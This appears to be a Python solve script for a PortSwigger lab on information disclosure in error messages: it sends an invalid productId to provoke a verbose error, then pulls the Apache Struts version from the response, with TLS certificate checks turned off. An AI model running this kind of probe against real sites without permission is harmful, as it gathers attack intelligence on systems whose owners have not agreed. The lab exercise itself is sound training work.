#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Information disclosure in error messages.

Triggers a verbose error by sending an invalid productId and extracts
the framework version from the error message.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def exploit(lab_host: str) -> str:
    url = f"https://{lab_host}/product?productId=abc"
    resp = requests.get(url, verify=False)

    match = re.search(r'Apache Struts [\d.]+', resp.text)
    if match:
        return match.group(0)

    return f"Version not found in response. Status: {resp.status_code}\n{resp.text[:500]}"


def main():
    parser = argparse.ArgumentParser(
        description="Extract framework version from verbose error message"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    print(f"[*] Triggering error on {args.lab_host}")
    version = exploit(args.lab_host)
    print(f"[+] Framework version: {version}")
    print("[*] Submit this version string to solve the lab.")


if __name__ == "__main__":
    main()
